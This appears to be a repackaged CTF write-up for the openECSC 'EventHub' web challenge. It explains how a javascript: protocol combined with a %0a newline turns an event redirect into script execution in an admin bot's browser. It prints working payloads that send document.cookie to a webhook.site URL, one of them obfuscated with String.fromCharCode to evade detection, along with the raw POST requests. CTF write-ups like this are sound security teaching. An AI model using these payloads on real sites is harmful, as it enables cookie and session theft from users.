# EventHub

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-2CF0633F5EEBD569`
> Repository: ZebaLive/ctf-writeups
> Original path: docs/2025/openecsc/web/eventhub/writeup.md
> Source: https://github.com/ZebaLive/ctf-writeups/blob/dbf15d82f8ec91bab6a2e1198691d8cfe38a7516/docs/2025/openecsc/web/eventhub/writeup.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `path_traversal`
**Platform:** Hub
**Difficulty:** 

## Description

EventHub lets users create events with arbitrary URLs (protocol + domain + path) that auto-redirect on the event page. The admin bot visits reported URLs on http://127.0.0.1/ with a non-HttpOnly cookie containing the flag. By creating an event with protocol=javascript and injecting a percent-encoded newline (%0a) in the path, I break out of the javascript:// comment and execute arbitrary JavaScript in the admin's browser context. This allows me to exfiltrate document.cookie to a webhook, capturing the flag. The exploit abuses browser URL decoding behavior where %0a becomes a real newline before the javascript: URL is interpreted.

## Concept

Reproduce the documented solution for EventHub and recover the flag.

## Objective

Reproduce the documented solution for EventHub and recover the flag.

## Prerequisites

- Python 3 with requests library webhook.site for flag exfiltration Browser DevTools for debugging

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 2/3 snippets parsed; none executed.

## Indicators

- Solution
- Piece 1: The Admin Cookie
- Piece 2: The Report Restriction
- Piece 3: The URL Construction

## Tools

python

## Phases

### exploitation: Solution

When I first opened the challenge, I saw a simple event management app. Users can: Create events with a name, protocol, domain, and path View event details at /event/ Report URLs to an admin bot The event detail page caught my attention immediately—it has an auto-redirect feature: First thought: "If I control event_url, can I make this redirect somewhere malicious?"

Documented artifact:

  if (new URLSearchParams(window.location.search).get("auto_redir") === "1") {
    window.location = "{{ event_url.to_url() }}";
  }

### analysis: Piece 1: The Admin Cookie

Looking at main.py, the admin bot does something interesting: Aha! The flag is in a cookie that's not HttpOnly, meaning JavaScript can read it. If I can execute JS in the admin's context, I win.

```python
driver.add_cookie({"name": "admin", "value": FLAG, "httpOnly": False})
```

### analysis: Piece 2: The Report Restriction

The /report endpoint only accepts URLs starting with http://127.0.0.1/: So I need to make my payload work via a URL on the same origin as the admin's cookie.

```python
if not url.startswith("http://127.0.0.1/"):
    return "Invalid URL", 400
```

### analysis: Piece 3: The URL Construction

When creating an event, the app stores protocol, domain, and path separately. The URL is reconstructed as: Key observation: There's NO validation on what protocol can be! It just lowercases it. What if I use javascript as the protocol?

```python
f"{protocol}://{domain}{path}"
```

### exploitation: Weaponizing the Exploit

I needed to exfiltrate the cookie to my webhook. Here's the JavaScript payload: To avoid WAF issues or detection, I obfuscated the webhook URL using String.fromCharCode(): (Not strictly necessary, but felt cool 😎)*

```javascript
fetch("https://webhook.site/8b78691f-3d1f-4ca1-bcaa-0bcb344a8508?c=" + encodeURIComponent(document.cookie))
```

### exploitation: Weaponizing the Exploit (command 2)

I needed to exfiltrate the cookie to my webhook. Here's the JavaScript payload: To avoid WAF issues or detection, I obfuscated the webhook URL using String.fromCharCode(): (Not strictly necessary, but felt cool 😎)*

```javascript
fetch(String.fromCharCode(104,116,116,112,115,58,47,47,119,101,98,104,111,111,107,46,115,105,116,101,47,56,98,55,56,54,57,49,102,45,51,100,49,102,45,52,99,97,49,45,98,99,97,97,45,48,98,99,98,51,52,52,97,56,53,48,56,63,99,61).concat(encodeURIComponent(document.cookie)))
```

### analysis: Step 1: Create the Malicious Event

I sent this POST request to /event: This creates an event with URL: javascript://x%0afetch(...) The app returned: Location: /event/

Documented artifact:
POST /event HTTP/1.1
Content-Type: application/x-www-form-urlencoded

name=x&protocol=javascript&domain=x&path=%0afetch(String.fromCharCode(104,116,116,112,115,58,47,47,119,101,98,104,111,111,107,46,115,105,116,101,47,56,98,55,56,54,57,49,102,45,51,100,49,102,45,52,99,97,49,45,98,99,97,97,45,48,98,99,98,51,52,52,97,56,53,48,56,63,99,61).concat(encodeURIComponent(document.cookie)))

### analysis: Step 2: Trigger the Admin Bot

I reported this URL to the admin: When the admin visits, the page auto-redirects to our javascript: URL, the browser decodes %0a, the newline breaks the comment, and our fetch() executes—sending the cookie to my webhook!

Documented artifact:
POST /report HTTP/1.1
Content-Type: application/x-www-form-urlencoded

url=http://127.0.0.1/event/?auto_redir=1

### flag_recovery: Step 3: Capture the Flag

Checking my webhook, I received: Decoding: admin= Flag captured!

Documented artifact:
GET /?c=admin%3DopenECSC%7Bi_hate_browser_differentials_%F0%9F%A4%AE_202c574bc2f5%7D

## Source

- Repository: `ZebaLive/ctf-writeups`
- Path: `docs/2025/openecsc/web/eventhub/writeup.md`
- Commit: `dbf15d82f8ec91bab6a2e1198691d8cfe38a7516`
- URL: https://github.com/ZebaLive/ctf-writeups/blob/dbf15d82f8ec91bab6a2e1198691d8cfe38a7516/docs/2025/openecsc/web/eventhub/writeup.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
